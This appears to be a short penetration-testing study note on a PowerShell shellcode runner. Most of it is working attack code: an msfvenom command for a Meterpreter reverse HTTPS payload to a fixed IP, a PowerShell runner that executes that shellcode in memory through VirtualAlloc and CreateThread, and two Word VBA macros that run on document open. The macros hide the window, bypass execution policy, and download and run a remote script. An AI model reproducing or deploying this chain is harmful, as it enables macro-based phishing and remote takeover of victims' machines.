# PowerShell Shellcode runner

* By default, child process will not die when Microsoft Word is closed
* Use _<mark style="color:red;">**DownloadString**</mark>_ method of WebClient class to download PS script diretly into the memory and execute it with the _<mark style="color:red;">**Invoke-Expression**</mark>_&#x20;
* PowerSehll calls C# and C# to call Win32 APIs

```sh
msfvenom -p windows/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 EXITFUNC=thread -f ps1
```

```powershell
$Kernel32 = @"
using System;
using System.Runtime.InteropServices;

public class Kernel32 {
    [DllImport("kernel32")]
    public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32", CharSet=CharSet.Ansi)]
    public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    
    // To avoid parent PS termintaed and reverse shell terminated as well
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern UInt32 WaitForSingleObject(IntPtr hHandle, UInt32 dwMilliseconds);
}
"@

Add-Type $Kernel32

# Replace the shellcode generated above
[Byte[]] $buf = 0xfc,0xe8,0x82,0x0,0x0,0x0,0x60...
$size = $buf.Length
[IntPtr]$addr = [Kernel32]::VirtualAlloc(0,$size,0x3000,0x40)
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $addr, $size)
$thandle=[Kernel32]::CreateThread(0,0,$addr,0,0,0)

# To avoid parent PS termintaed and reverse shell terminated as well
[Kernel32]::WaitForSingleObject($thandle, [uint32]"0xFFFFFFFF")
```

```vba
Sub MyMacro()
  Dim str As String
  str = "powershell (New-Object System.Net.WebClient).DownloadString('http://192.168.0.74/run.ps1') | IEX"
  Shell str, vbHide
End Sub

Sub Document_Open()
  MyMacro
End Sub
Sub AutoOpen()
  MyMacro
End Sub
```

or

```vba
Sub MyMacro()
  Dim strArg As String
  strArg = "powershell -exec bypass -nop -c iex((New-Object System.Net.WebClient).DownloadString('http://192.168.0.74/run.txt'))"
  Shell strArg, vbHide
End Sub

Sub Document_Open()
  MyMacro
End Sub
Sub AutoOpen()
  MyMacro
End Sub
```
